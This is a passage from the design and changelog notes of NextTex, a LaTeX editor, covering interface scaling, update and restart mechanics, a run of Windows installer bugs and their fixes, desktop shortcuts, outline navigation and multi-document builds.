download, a slide deck, a duplicate under another name, a text file with
a `.pdf` suffix), through the real `pdftotext` and the real Crossref.
Three things were wrong, each now a test over a page of `pdftotext` text
kept in `tests/fixtures/`. Crossref answered `429 Too Many Requests` after
ten papers, because two lookups per paper went out back to back with no
pause, and the rest of the folder was lost to it; a refusal that names a
wait is now waited out and asked again, up to three times, and once a
publisher has refused once the run keeps a second between lookups. PLOS
prints a DOI under every figure, `...pone.0012361.g001`, and a figure's
DOI was offered as a paper of its own; a figure's or a table's component
is stripped, since the paper is what it names. And eLife's typesetter
breaks its DOI line with zero-width spaces, which `pdftotext` keeps, so
`10.7554/eLife.110034` was "No DOI printed in it"; invisible characters
are removed before the DOI is looked for. On the second run every one of
the seventeen papers with a printed DOI was added, the chapter was
refused because the cited paper's title is not on its page, the two arXiv
preprints and the slides said "No DOI printed in it", the scan, the
truncated file and the text file said nothing could be read, and the
duplicate was counted once.

## 18. Two installs, updating from the page, and a size the reader chooses

Three things, and each one turned on a fact that had to be measured rather
than reasoned about.

### Why the interface size is a `zoom`

The type scale is fixed pixels and so is the geometry around it: `h-[28px]`
controls, `h-[26px]` rows, `w-[264px]` cards. Scaling only the type would put
21px text in a 28px control. So the interface size scales the whole
composition: `zoom` on `#root`, which is the parent of *every* view, including
the loading, sign-in and project-list screens that return before the editor
shell is ever built. One line covers all of them, with nothing threaded
through `App`.

Editor text is the opposite case and gets the opposite mechanism: one CSS
variable on `.cm-scroller`, with a **unitless** line height so it tracks the
size. A fixed `22px` under 21px text is unreadable. The gutter follows at the
ratio it had at the default.

**Weight is a second variable, and the page it is drawn on gets a vote.**
Dark type on a bright ground looks thinner than light type on a dark one at
the same weight, the ground bleeds into the strokes rather than the strokes
into the ground, so a monospace face set at 400 that is right in the dark is
spindly on white. `--nx-editor-weight-lift` is that compensation, and it is a
**palette** token (100 in `.nx-theme-light`, 0 in `.nx-theme-dark`) rather
than a rule keyed on the theme, for the same reason `--on-pen` is one: the
editor can be handed one palette while the app is in the other, and a rule
that asks the *root* what theme it is gets the wrong answer inside that. The
three papers inherit it by being applied together with `.nx-theme-light`. It
is the same move, in the same direction and for the same reason, as the
`--ink-3` lift the papers already make: a thing that is measurably identical
can still be perceptually lighter, and the palette is where that is
corrected.

Settings → Editor weight is the writer saying the compensation went too far
or not far enough. Three stops, and three is all there is room for: the face
is five static weights rather than a variable one, so the steps are 100 apart
or they are nothing; a light page spends one of them before the writer sees
it; and a control sequence is set 200 above the prose. So the top stop is
already 600 prose and a command at the 700 ceiling on a white page, and a
fourth at 600 would put 700 prose there: a face with its counters filling
in, under a command that can no longer outweigh it. 300/400/500 reaches
300–600 for prose and 500–700 for a command, and that is the whole of the
usable range.

Two consequences worth stating. The stops are **named**, Lighter, Normal,
Heavier (it read Bolder until the overhaul's sheet, where the direction page
made it the pair of Lighter): rather than numbered, like the preview quality's and unlike the two
size rows above them: "Regular" would be a lie on four of the six editor
grounds, where the palette has already added a step. And the command weight
had to stop being a hard-coded 600, in the `.nx-syn-*` rules and in
`latexHighlight` alike, because the prose can now reach 600 itself: on a white
page at the heaviest setting the source would have gone flat, and the subtle
mode has nothing but weight to tell a command from a word.

**`zoom` leaves the app straddling two coordinate spaces, and the two halves
are not symmetrical.** Measured in Chrome at 150% rather than assumed:

- **Reads are in viewport pixels.** `getBoundingClientRect()` on an element
  inside the zoomed subtree returns 900 for something whose own `left` is
  600px. `MouseEvent.clientX` and `window.innerWidth` agree with it, so reads
  can safely be compared with one another.
- **Writes are in zoomed pixels.** `style.left = "600px"` on a fixed element
  inside the subtree renders at viewport 900.

So the bug is never in the reading. It is in taking something read and either
writing it back as a style, or comparing it against a literal from the
stylesheet, both of which live in zoomed space. `viewport.ts` holds the
conversion; eight sites use it. The rule for new code: **convert once, at
capture**, so anything stored in state is already in the space a style is read
in. Converting again at the point of use double-counts, which is exactly the
bug that arises when the capture and the use are in different files.

Two consequences that are easy to miss:

- The preview would have gone soft. Its canvas is sized from
  `devicePixelRatio`, which `zoom` does not change, and *nothing invalidated
  it*, a scale change is not a relayout. The resolution is read per render
  and an appearance event marks the pages stale.
- Container queries need no help. `Status.tsx` and the `@[208px]:` rules in
  `Chat.tsx` measure their container in its own scaled space, so a larger
  interface drops optional segments sooner. That is correct: bigger text does
  leave less room.

Ctrl-wheel over the editor steps the text size, mirroring the preview's own
gesture, and, like it, the listener must be native, because React registers
`wheel` passively and `preventDefault` inside `onWheel` is ignored. There are
deliberately **no** Ctrl-plus/minus bindings: the browser owns those, they are
what a reader reaches for first, and browser zoom already scales this app
correctly. Taking the keys away to do a worse version of what they already do
is a net loss.

Theme, interface size and editor size live behind one button in the rail
header. The theme costs a second click; in exchange the related controls fit a
32px header at its narrowest width. The trigger was `Aa` while the surface held
three typographic controls, and is a cog now that the same surface also decides
whether the document compiles as you type: a cog is what people look for when
the thing they want is not on screen anywhere else. Neither is the sun and moon
that came before both, because that glyph already means *switch the theme*, and
making it open a menu instead would break a meaning the app had taught.

What it opens is a sheet rather than a popover. Thirteen rows in a 248 px column
is a preferences window pretending to be a menu, and the length was the smaller
half of the problem: rows answering to entirely different things, how this
machine looks, how this project builds, who may open this install: sat in one
undifferentiated stack, and nothing said which of those travelled with the
project. It is two columns of named groups now, each with the subtitle it
needed, and "Kept in the project, not on this computer" is the sentence that
had nowhere to live.

### Which commits count as an update

NextTex is always a git checkout, no package, no version string, so "is
there an update" is a question about `git`. The interesting half is the second
question. Most commits to a project like this one change documentation or
tests, and telling somebody every session that three commits exist when none
of them changes the program they are running is a nag rather than a service.

Every commit is classified by the paths it touches: `frontend/` is
*interface*; `docs/`, `README.md`, `LICENSE`, `tests/`, `e2e/`, `bench/` and
`examples/` are *neither*; everything else, **including anything
unrecognised**, is *app*. Failing towards "something changed" is the right
direction: a wrong "nothing to see here" costs more than a wrong alarm.
`scripts/` counts as app because it changes what the *next* update does.

The label and the rebuild question are **separate fields**, which was learned
the hard way. Reading "does the bundle need rebuilding" off the single label
meant a commit touching a Python module *and* a React component came back
"app" with `rebuild` false: new server code installed behind the interface
that was already built, which is the exact failure the check exists to
prevent.

The screen fires the check after it has rendered and never awaits it, and the
fetch gets a ten-second timeout of its own rather than the module's 120: a
fetch with no route to the network would otherwise hang for two minutes on the
screen the writer opens every session. A check nobody asked for is silent when
it fails; an install on an offline tailnet must not open onto a red line every
morning.

**Asked and unasked are two different questions, and setting an update aside
only answers one of them.** `Not now` writes `head:behind` into this browser's
storage and the card stops appearing, which is right for the check that runs
when the screen opens and was wrong for everything else. The test was applied to
the render rather than to the check, so it also swallowed every result the
writer had pressed a button for: the request went out, the server answered past
its own cache, and the answer was discarded on the way to the screen. The button
visibly did nothing, and since the key only moves when upstream gains a commit,
it went on doing nothing. The dismissal is scoped to an unasked check now, which
is the same distinction the failure path four lines above it already makes.

**And the line it leaves says what it knows.** It used to read `Check for
updates`, which is indistinguishable from never having checked. An update put
off until a quieter afternoon has to leave something on screen to come back to,
so the dismissed state reads *"An update is waiting."* with a `Show it` beside
it: `--ink-3` at `micro`, the same grey line the docs-only case uses, which is a
fact rather than an alarm. `Not now` keeps the report rather than discarding it,
which is what lets that line exist, and marks it unasked, so a dismissal and a
reload arrive at the same branch by construction rather than by coincidence.

### Restarting, and why it is a nonce

`serve()` keeps its `uvicorn.Server` objects as locals and `main.py` holds no
reference to them, so **no route can ask for a graceful shutdown**. The exit
*is* the restart: systemd's `Restart=on-failure` and launchd's
`KeepAlive.SuccessfulExit=false` both bring a service back after a non-zero
exit and leave it down after a clean one. Windows registers a logon task,
which is not a supervisor: a task that ends stays ended. For a long time the
writer there was told to start it again, which for a server the task had
started meant finding Task Scheduler. Now the server arranges its own return
before it leaves: a hidden PowerShell helper, started out of the task's job
so it outlives the exit, waits for the pid to go and starts the task again,
or the Startup shortcut, or the same command line. It writes each step to
`restart.log` beside `server.log`, one line per step and a line for a
failure, so a restart that did not happen is a helper that can be asked.
Supervision is detected from `INVOCATION_ID` or `XPC_SERVICE_NAME`, and on
Windows from PowerShell being there, which it always is.

The page then polls for a **boot nonce**, regenerated once per process, not
for the commit sha. The question being asked is "did a different process
answer", not "did the code change": an update that pulls nothing still
restarts, and waiting for a sha that never moves would time out for no reason.
A tab that *joins* a running update starts that poll immediately rather than
waiting for the stream to end, because the stream replays the output collected
so far but not the `done` event, a tab arriving after the job finished would
otherwise wait for a message that has already been and gone.

**An inherent property worth knowing: the code that performs an update is the
old code.** A bug in the updater is therefore only fixed one update later.
That is not a design choice and cannot be avoided; it is a reason to keep this
path small and to test it against a real service, which the browser tier
cannot do: it spawns the server itself, with no supervisor, so a non-zero
exit simply kills it.

### Two installs on one machine

One environment variable, `NEXTTEX_INSTANCE`. Unset is the ordinary install
and nothing changes. Set, it moves the state directory aside
(`~/.local/share/nexttex-dev`), names the service `nexttex-dev`, and derives a
default port from the name, because two NextTex both defaulting to 8450 means
the second refuses to start with a message about a port rather than about what
the person was doing. The name is validated as a single path segment: it is a
label, never a way out of the directory.

A named instance carries a badge in the rail, on the project list and in the
tab title, in `--warn` rather than the accent, because it is a caution rather
than a feature. The ordinary install shows nothing: almost every install is
the only one on its machine, and a badge reading "the normal one" is noise.

### The install line that stopped on its own options

Reported from a Windows machine, one line in: `irm ... /install.ps1 | iex`
answered with "the attribute cannot be added because variable Tex with value
would no longer be valid", and nothing was installed.

`iex` has no script file to bind parameters against. It runs the `param`
block in the caller's scope, where each entry becomes a variable with an
attribute attached rather than a parameter with a default, and a
`ValidateSet` that forbids its own default is then an attribute that cannot
be applied to the value sitting in the variable. `-Tex` was simply the first
of three.

What makes it worth writing down is that it held for months by accident. The
only validated option used to be `-Bind`, and its default was `localhost`,
which is a member of its own set. Adding `-Tex` and `-Agent` and giving all
three an empty default broke a rule nobody knew was being kept. The empty
string is now a member of each set, since the empty string is what "not
answered yet" means here.

The check for it lives in the cross-platform tests rather than the
PowerShell ones, because the PowerShell tests skip on the machine this is
written on and this is a Windows-only failure. A `pwsh` test runs the real
prologue too, in CI, with everything after the `param` block cut off so that
testing the install does not perform one.

### Two more things the same Windows machine found

With the options fixed, that install ran to the end and printed a URL, and
two of its steps had failed on the way past without stopping it.

**TinyTeX ships a wrapper that cannot work.** We fetched
`install-bin-windows.bat`, which is four lines whose entire job is to fetch
`install-bin-windows.ps1` and run it. It fetches it with `curl.exe -fsSLO
'https://...'`, and cmd.exe does not strip single quotes, so curl was handed
a URL starting with one and answered "URL using bad/illegal format". The
next line then ran a script that had never been downloaded, and the line
after deleted it. Three errors, no TeX, and the install carried on. Nothing
here can repair somebody else's batch file, so we now fetch the script it
was reaching for.

**One cmdlet cost the whole interface.** `fetch-interface.ps1` stopped on
"the term 'Get-FileHash' is not recognized", which is what a `powershell`
older than 4.0 says. It had already downloaded the tarball and the
checksum, because `Invoke-WebRequest` is 3.0, and everything else in the
script is 3.0 as well: one call was holding the floor a version higher than
the rest of it. The .NET SHA256 class underneath is available wherever this
runs, so the checksum is computed from that instead, and the check itself
stays required rather than becoming advisory on old machines.

The test for it is worth more than the fix. A hand-rolled digest is exactly
the kind of code that returns a plausible wrong string for ever, so the
`pwsh` test compares what the function produces against Python's `hashlib`
rather than checking that it ran. Alongside it, a plain Python test refuses
any cmdlet newer than 3.0 in any shipped script, since that is a rule the
next person would otherwise have to know.

What neither of them can fix is the third failure in that log: Anthropic's
own `install.ps1` stopped on the same missing cmdlet. An old `powershell` is
a real thing on real machines, and the only honest thing to do about
somebody else's script is to say so.

### The cmdlet that was there, on a machine that could not see it

The previous entry got the cause wrong, and the way it was wrong is worth
keeping. `Get-FileHash` was missing from the install log, `Get-FileHash`
arrived in PowerShell 4.0, so the machine was old. It was not old. It runs
Windows 11 with PowerShell 7.6.5 and Windows PowerShell 5.1 side by side,
and both have the cmdlet. One missing name had been read as a version
number.

What is actually happening is that the two PowerShells use the same
variable, `PSModulePath`, for different directories. The install line is
typed into pwsh 7, so pwsh 7's module path is inherited by our Python
installer, which passes it to the `powershell.exe` it starts. 5.1 then sees
two copies of `Microsoft.PowerShell.Utility`, PowerShell 7's sorting first
because `c:\program files\powershell\7\Modules` comes before the
system32 entry, imports that one, and `Get-FileHash` is not in what it
exports.

It was settled by spawning the same child three times with only that one
variable changed: inherited, the cmdlet was missing; removed, present;
forced to 5.1's own value, present. Removing is what we do, because
PowerShell rebuilds its default when the variable is absent, so nothing
here has to know the right value for a machine it cannot see.

Three details in that finding are worth more than the fix.

**The bug is invisible by hand.** A `powershell.exe` started directly by
pwsh 7 gets a clean 5.1 module path; the pollution only arrives through an
intermediary that is not itself PowerShell. So anyone reproducing this at a
prompt sees it work, and only the installer fails. That is why it survived
three installs and two wrong diagnoses.

**`os.environ` upper-cases its keys on Windows.** `env.pop("PSModulePath")`
therefore removes nothing while looking exactly like it worked, and a first
attempt at the fix produced a convincing false negative. The comparison has
to be case-insensitive, and the test uses an upper-case key for that reason
alone.

**Three spawn sites, not one.** The installer's `Console.run` is the one
place the *install* starts a child, which is the whole design of that
module, and it is easy to read that as the only place anything is started.
It is not. The settings sheet starts the Claude CLI installer on its own,
and the in-app update button starts the updater from the server, which
inherits its environment from whatever launched the server. The first two
were corrected together; the third was found by somebody reading the fix
rather than the bug, which is the better time to find it.

The first attempt at guarding that was worse than nothing, and the way it
was wrong is the part worth keeping. It named the three files, asserted that
each mentioned `child_env` somewhere, and skipped those three in the sweep
over everything else. Both halves were weak in the same direction: the
assertion passes on an import line, and the exemption means the three files
most likely to grow a fourth spawn were the three least protected. A guard
that is inverted like that is worse than an absent one, because it reports
that the rule is being kept.

What replaced it asserts on the call rather than the file. The test parses
each source file, finds the calls that start a process, and requires
`env=child_env(...)` on every one that sits in a function naming PowerShell,
with no file exempted; the three known sites are additionally named by
function and checked call by call. The list of spawning names is wider than
what the code uses today, because the rule is about what somebody reaches
for next.

It was then checked by breaking it: with the correction deleted the guard
fails, with a fresh PowerShell spawn added inside an already-listed file it
fails, and with both restored it passes. A test written to catch a mistake
that has already been made should be made to catch it once, or it is only a
claim.

### An interactive test that was not one

Found in the same pass, on the same machine. `Test-Interactive` gated the
directory prompt on `[Environment]::UserInteractive`, which tracks the
window station rather than the keyboard: it reports true inside a child
started with its input on the null device, which is precisely where
`Read-Host` waits for an answer that can never arrive. Redirected input is
the part that means nobody can type, and it stays false in a real console
even for `irm | iex`, so both are checked now.

### An install that said Ready and had skipped the step that mattered

The verification run succeeded in sixteen seconds and exposed a different
bug on the way past, which is the best thing a verification run can do.

It ended with a note saying there was no tlmgr, so latexmk, biber, synctex,
chktex and texcount were still missing and a project using them would not
build. Both halves were false. `tlmgr.bat` and `latexmk.exe` were sitting in
a directory the installer had printed on screen two lines earlier, under
"already here".

TinyTeX does not put its bin directory on PATH. The installer knows this and
has a function to fix it, and that function was called in exactly one place:
the branch where TinyTeX had just been installed. A machine that already had
TeX skipped the whole block, so PATH was never corrected, and the question
four lines later was a bare `shutil.which`, which answered no to everything.
The install then skipped the step that would have added the four that were
genuinely absent, and exited successfully.

The irony is in the comment above that question. It explains, correctly,
that the survey's answer is stale on a fresh machine and so the question is
asked again. The survey asks it properly, consulting the TeX directory as
well as PATH. The re-ask asks it badly. Fixing the staleness had quietly
dropped the directory-aware half, which is the third time in this
investigation that one idea existed in two places and the second one was the
one that ran.

So there is now one `tex_tool` in `survey.py` that both callers use, PATH is
corrected before anything asks what is installed rather than only where
something was installed, and the five tool names live in one tuple. The
suffixes matter too: TinyTeX ships `tlmgr.bat` next to `latexmk.exe`, and
the old survey code checked `.bat` for one and `.exe` for the other.

**Why this one is worse than a crash.** It fires only when TeX is already
present, so it cannot happen on a first install and must happen on every
one after that. The person is told the install worked. They find out it did
not days later, when a build fails, with nothing to bring back. A failure
that reports success is not a smaller bug than one that stops; it is the
same bug with the evidence removed.

### Detection and execution disagreeing about one word

Fixing the previous bug unblocked the step it had been skipping, and the
step failed immediately:

    Adding biber, synctex, chktex, texcount  FAILED
      [WinError 2] The system cannot find the file specified

On a machine where tlmgr was present, working, and had just been detected.
`shutil.which("tlmgr")` returns `tlmgr.BAT`, because it honours PATHEXT.
`subprocess` without a shell goes to `CreateProcess`, which appends only
`.exe` to a bare name and cannot find a `.bat`. The installer ran
`["tlmgr", "install", ...]`, so it asked one function where the tool was,
threw the answer away, and asked a different function to run the name.

That is the third appearance of the same shape in one afternoon. A bare
`shutil.which` that could not see the TeX directory. A `which` bound too
early in a default argument to be replaced. And now a resolved path
discarded in favour of the string it was resolved from. In all three the
code contains the right question and something between the question and the
answer makes it unaskable, which is why they read as correct.

So `tex_tool` returns the path rather than a boolean, and
`install_tex_extras` takes that path with no default, because a default of
`"tlmgr"` is the bug wearing a hat. Twenty-six lines below it, the npm step
already read `shutil.which("npm") or "npm"`: npm is `npm.cmd` on Windows and
somebody had met this before, in the same file, without the lesson reaching
the function above.

**Windows-only, which is why it lasted.** On Linux and macOS `tlmgr` is an
extensionless executable and the bare name resolves, so every test and every
developer install was blind to it. The test now stubs a `.BAT` path
deliberately: a stub returning a bare name would pass whatever the code did,
which makes it a test of nothing.

### A refusal that arrived as a success

Reported from Windows: clicking Sign in with Claude showed "Starting..." and
then nothing, for ever.

The server was not silent. `start_login` checks for a pseudo-terminal, finds
none on Windows, and answers with a sentence naming both ways out: run
`claude auth login` in a terminal once, or use an OpenAI key. It answers with
HTTP 200 and `{ok: false, error}`, because a refusal is not a server fault.
The sign-in pane awaited that call inside a `try`, caught nothing, and went
straight on to open an event stream for a login that had never started. The
one screen that could have shown the explanation was the one that discarded
it.

So the shape of the bug is a status code and a body disagreeing, and the
caller believing the status code. It is the same family as the rest of this
chapter: `shutil.which` and `CreateProcess` disagreeing about a name, a
survey and an installer disagreeing about what "installed" means. Two
answers to one question, and the code consulting whichever is easier to
reach.

The check lives in `loginRefusal` rather than inline, so it can be tested
without rendering a React tree, and so that the rule has a name. A caller
that only catches exceptions is not reading the whole answer.

### A hidden window that reported nothing

The last of the Windows run, and the one that took longest to see because
there was nothing to see. The installer started the server with
`pythonw.exe`, chosen so that logging in did not leave a black rectangle on
the desktop. It does achieve that. It also discards stdout and stderr
entirely, so a server that died on startup died in silence: no window, no
message, no file. The installer printed "started", then "Ready", then a link,
and the browser said the site could not be reached.

`python.exe` runs it now, the window is minimised rather than absent, and
everything it writes goes to `server.log` and `server.err.log` beside the
install log. A minimised window that reports is worth more than a hidden one
that cannot.

That was checked on the machine it was written for, and the check found the
next thing. The server was up, the port was serving, the shortcut had been
rewritten, and both log files were nought bytes after an hour. Not a
redirect failure: Python block-buffers stdout when it is a file rather than
a console, so a process that stays up writes nothing into it however much it
prints, because the buffer never fills and it never exits to flush. Measured
both ways rather than argued: after three seconds a live child's stdout file
was empty and its stderr file was not, and with `-u` the banner was there at
once. So the launcher passes `-u`, on the shortcut as well as the immediate
start.

The reason it matters is that emptiness is what a person reads that file
for. Unbuffered, empty means it never got there. Buffered, empty means
nothing at all, and the success message was naming that file by name while
the installer's failure note named the other one. The reassuring message
pointed at the file that could not contain anything.

**And the installer now checks the address before it prints it.** Printing a
link is not the same as there being something at the end of it, and that step
had never looked. So on an install that undertook to start the server, the
port is polled until it answers or twenty seconds pass, and a silence becomes
a note naming the log rather than a link that fails in the browser a moment
later. Only where the install said it would start something: somebody who
declined that has nothing running on purpose.

That check is the general form of most of this chapter. Every bug here was a
success reported without being verified: an install that skipped tlmgr and
said Ready, a sign-in refusal read as a start, a launch that printed
"started" into the dark.

### An install that succeeded, reported as a failure

From a second Windows machine. The in-app Claude setup ended in red, saying
the CLI had not installed. The installer's own output was still on the screen
above it: "Claude Code successfully installed", version 2.1.267, location
`C:\Users\<name>\.local\bin\claude.exe`. It had installed perfectly.

Between those two messages is a warning the official installer prints, and it
is the whole story: the directory it wrote to is not on PATH, and it asks the
person to add it by hand through System Properties. So the ordinary outcome
of a successful Windows install is a CLI that exists and that `shutil.which`
cannot see. Our fallback looked for `~/.local/bin/claude` with no extension
and missed `claude.exe`, which is the same mistake as running `tlmgr` by a
name Windows cannot resolve: found by the eye, missed by the code.

The second half is worse and would not have shown up until later. The SDK
that actually runs the agent does its own lookup, on PATH, and we had never
told it what we found. So even with detection fixed, the agent would have
failed to start on the machine where the setup screen had just reported
success. `cli_path` now carries the answer across, and there is one resolver
rather than two opinions.

This is the same shape as the rest of the Windows run: two ways of asking
where something is, and the code taking the one that is easier to reach.

### Something to double-click

Asked for directly: a shortcut on the desktop after a successful install, on
every platform, and on Linux only where there is a desktop to put one on.

**It launches rather than bookmarks.** The obvious shortcut is the URL the
installer prints, and it is the wrong one. That URL carries the access token,
so a file on the desktop becomes a second copy of it; it goes stale the
moment the port or the token changes; and it does nothing at all when the
server is not running, which is exactly the state somebody double-clicks in.
So all three platforms run `server/run.py --open`, which reads the
configuration, opens the browser if the port already answers, and otherwise
starts NextTex and opens the browser once it does. One source of truth, and
it works from both states.

Waiting for the port rather than sleeping first: opening the browser
immediately shows a connection error on a cold start, and a fixed delay is a
guess about how long an interpreter takes on somebody else's machine.

**Three files, because three platforms disagree.** A `.desktop` entry with
`Terminal=false` on Linux, a `.command` on macOS, and a `.lnk` on Windows
written from PowerShell, because a `.lnk` is a COM object and because
`GetFolderPath('Desktop')` is the only thing that knows where the desktop
really is once OneDrive has moved it. `XDG_DESKTOP_DIR` is consulted first on
Linux: a desktop called `Skrivebord` with an empty `~/Desktop` beside it
would otherwise get the shortcut in the one nobody looks at.

**It is on the plan, and that is the point.** The plan screen ends with
"Nothing outside this directory is written", and that sentence is most of why
anybody trusts the screen above it. A file appearing on the desktop under it
would make it false, so the shortcut is a seventh item somebody can decline,
and the promise names it when it is going ahead.

The subtle half of that was a fixed item still reporting its default. On a
headless machine the item reads "no desktop on this machine, so there is
nowhere to put one" while `choice()` went on answering "yes", so the plan
promised a shortcut that was never going to be written. Fixing the text
without moving the default would have left the screen lying in a quieter way
than before.

**The sentence became a list.** A Mac user's report on 26 October 2026
pointed out that it was false on every install: the settings and the log
live in the state directory, a login agent goes into
`~/Library/LaunchAgents`, and TeX's own installer links its programs onto
PATH. So the plan now ends with "Outside this directory, the install writes
only:" and one line per place, built by `outside_writes` from the same
choices the steps read. The state directory is always first, since every
install writes it.

The same report found the Mac's TeX step waiting on a password nobody could
see. TinyTeX's script asks sudo for one to put TeX on PATH, and sudo reads
the terminal directly, so its prompt was drawn over by the spinner. NextTex
finds its TeX without PATH, so on a Mac the script is run with `--no-path`,
and the TeX step prints the one `export PATH=...` line to add to `~/.zshrc`
for a writer who wants TeX in a terminal too. Linux keeps the script's own
links in `~/.local/bin`, which ask for nothing, and the list names them.

The reporter's follow-up on 4.42.1 found the retry drawn as a failure: a red
cross over "Adding biber, synctex, chktex, texcount", made good by the next
two steps. A step can now name a failure it expects, through `expected` on
`Console.run`, and such a failure settles with a dot and a sentence, "tlmgr
needs to update itself first". The last lines under a real failure leave out
rules and the lines tlmgr prints on every run, and wrap rather than stop at
the edge of the window.

The third report from that Mac was a blank preview on a new project. The
article, NextTex's default template, loads parskip, microtype, siunitx,
tikz and biblatex, and TinyTeX's bundle has none of them. The New project
sheet already installs what a template's `[needs]` names before the project
opens, but only the venue templates had that table, because every machine
that had built the article had a fuller TeX. Every template now has the
packages a clean TinyTeX asked for, measured by building each one on a
fresh TinyTeX and installing what each failed build named until it was
clean, and the sheet says "Installs parskip" for the article the way it
always has for a venue.

## 19. Navigating a long document, and where the agent's controls belong

Three changes, all of them about a project that has grown past the size the
first design assumed: a rail that could only list files, an agent header with
five things in it, and a panel that had to be folded by hand.

### The rail is a stack of panels, and Files is one of them

The rail held one thing that could not fold, the file tree, and three that
could: the trash, the papers, and what the agent reads. (Git was a fourth
that could not, and it is a panel like the others now, see the end of this
document.) That was right when a project was a handful of files. It stops being right the moment a
document is long enough that finding a section matters more than finding a
file, because the tree then occupies the whole rail to answer a question
nobody is asking.

So **Files becomes a panel like the others**: a 26px header with a label and a
chevron, in the same idiom as `TrashPanel`. It keeps `flex-1` when open, so
nothing about the ordinary arrangement changes. Folded, it gives its height to
Sections.

The tree is **unmounted when folded rather than hidden**. It owns a 700ms
type-ahead and a roving tab stop, and both would still answer the keyboard
from behind a closed panel, a key press that jumps a list you cannot see is
worse than one that does nothing. The cost is that the tree's expanded
folders reset when it comes back; that state was never persisted across a
reload either, so this loses nothing that survived a refresh.

### Sections reads the source, not the .toc

LaTeX already writes a table of contents, into `main.toc`. Using it was the
obvious first thought and the wrong one: a `.toc` exists only after a
successful build and describes the document as it was when that build
started. A writer adding a section wants it in the outline while they are
still typing the title, not one compile later, and a document that does not
currently compile would have no outline at all, which is exactly when
navigating it is hardest.

`frontend/src/outline.ts` therefore parses the buffer. It scans once with an
index rather than matching per line, because three things fall out of that for
free: a title can run across lines, a `%` can hide a heading, and a
`verbatim` block can contain something shaped like one. Line numbers stay
exact, which is what the jump needs.

`\include` and `\input` are listed alongside the sectioning commands and sit
at chapter depth, because **in a skeleton document they are the outline**. A
dissertation's `main.tex` contains no prose and eight `\include` lines; its
table of contents is that list. Clicking one opens the file it names,
resolved against the main file's directory rather than the including file's,
which is how LaTeX itself resolves it.

The outline is recomputed on a 250ms timer behind the keyboard. That timer
used to be the autosave's, and the outline was deliberately refreshed
*before* the save, so that a file whose save was refused did not show the
outline it had when it was last written for as long as the conflict stood.
There are no refused saves any more (§22) and the timer is now only about not
re-parsing a long chapter on every keystroke. `sameOutline` compares the
result and keeps the old array when nothing moved, so typing prose does not
re-render the panel.

The row under the caret is marked with `aria-current` and a small dot rather
than a rule or a heavier weight: the mark moves as the writer types, and a
mark that changes a row's size would shift every row below it several times a
minute. Above the first heading nothing is marked, because that is a real
place to be in a file and not a reason to point at the first section.

### The agent's controls moved under the box

The chat header is 32px and carried the name, what the agent is doing, the
Auto chip, Stop, the usage tally, an overflow menu and a fold chevron. Seven
things in a bar that narrows to 280px is four too many, and the overflow menu
was where the crowding had already been swept.

New conversation, model and auto mode are now **icons in a row under the
composer**, beside Send, with "Template and voice" joining them. Every one of
them is something you reach for while writing the question, so under the box
is where the hand already is; and the row costs no more width than the single
text button it replaces.

Two rules held while moving them:

- **The Auto chip stays in the header.** The icon is the *toggle*; the chip is
  the *state*. A mode that disables the permission fence and survives a
  restart has to be visible without opening anything, and the header is the
  part of the panel that is always on screen.
- **The confirm still asks in place.** "New conversation" opens its two
  buttons above the composer rather than in a dialog, in the same idiom as
  the setup block, so the sentence has room to say that the record is kept.

The icons are five hand-drawn paths at 13px. An icon set would have been
faster to write and would have cost tens of kilobytes on a bundle with about
24kB of headroom.

The model popover opens upward from its button and dismisses through the
anchor-aware `useDismiss`: the same hook, with the same trigger ref, that
the usage panel needed. Any new toggle popover in this app must pass its
anchor or it will close on `pointerdown` and reopen on `click`.

Since the backlog run the model menu, the mode menu and the template-and-
voice panel arrive on first open rather than with the panel: they are one
lazy chunk, `ComposerMenus.tsx`, and the strip's buttons stay where they
were. Two things follow. Each panel puts focus on its own first choice
when it mounts, because an effect in the parent keyed on the opening runs
before the chunk has arrived and finds nothing to focus; and the words the
bolt's aria-label reads live in `mode-words.ts`, on the entry side, so the
label is right before the menu that lists them has been fetched.

### Several previewed documents

A project builds one document per previewed file rather than one per
project. `esi.tex` beside `main.tex` is the case: two documents in one
folder, neither including the other, and before this the only way to build
the second was to make it the main file and change it back.

Three things had to become per-document that were per-project: the preview
stand-in (now named after its document and written beside it, which is what
the compiler's module docstring always said it needed), the scope marker
recording whether a PDF is whole or an `\includeonly` slice, and the
scheduler with its own idea of whether the next build must be a full one.
Jobname collisions are refused with a 409 rather than worked around: two
documents whose stems match would each serve the other's page, and a build
directory per document would move `main.pdf` and break every Makefile
pointed at it.

**What rebuilds on a save is decided by `nexttex/deps.py`**, which follows
`\input`, `\include`, `\subfile`, `\includestandalone`, `\import`,
`\bibliography` and `\includegraphics`. Its two fallbacks are asymmetric on
purpose: an unrecognised `.tex` goes to the first document only, because the
usual unknown is a file just created and not yet included anywhere; an
unrecognised asset goes to every document whose sources name it, by its
whole file name or by its stem where TeX supplies the suffix, because
under-attributing one leaves a preview that silently stops updating and the
name is what a `\usepackage`, a `\graphicspath` figure, an `\inputminted`
listing or a pgfplots table has to write down. A file no source names
rebuilds nothing: until 1 November 2026 it rebuilt every document, and a
calculation writing scratch files inside a project folder kept all five of
its documents building for two hours.

**Builds queue rather than run together**, one at a time across the project,
with the visible tab first. Each scheduler already serialises itself, but two
`latexmk` runs in one build directory would write over each other's
`.fdb_latexmk` and biber temporaries. There is no preemption: a running build
is never abandoned for a newer one of a *different* document, and superseding
a build of the *same* document happens before the queue is joined, a request
that queued first would otherwise wait for a slot held by the build it means
to replace.

Below 900px the preview has no header of its own, so the strip shares the
row that carries the source/preview toggle. Without that there was no way to
change document with a mouse at that width: the same hole the agent button
had, in the same place, for the same reason: a control that lives in a pane
disappears with the pane.

### Text on the page can be selected

The preview was a canvas, so the page was a picture: it could not be
selected, searched or copied out of, which for a document somebody is quoting
from is most of what a PDF is for. Each page now carries a `pdf.js` text
layer, transparent spans positioned over the glyphs, built only for pages
on screen and only once per page per build.

Held to the pinch benchmark, which is the thing that could have made this a
bad trade. Over sixty wheel events in twenty frames: layouts stay at 40, the
number that mattered, and the whole gesture costs about 3.8 ms more in style
and script, under 0.2 ms a frame. During a zoom the layer is transformed
rather than rebuilt, because rebuilding several hundred spans per frame is
precisely the cost the coalescing handler exists to avoid; without it a
selection made mid-gesture would land a word out.

Pointer events pass through the layer and are taken only by its spans, so the
double-click that jumps to the source still reaches `.nx-page` beneath it.

### One shortcut, and why it is not Super-A

The agent panel is two different things depending on width: below 1400px an
overlay that slides over the preview, above it a column that folds. One
shortcut has to do whichever is on screen, and opening it puts the caret in
the box, a shortcut that opens a panel you then have to click into has saved
nobody anything.

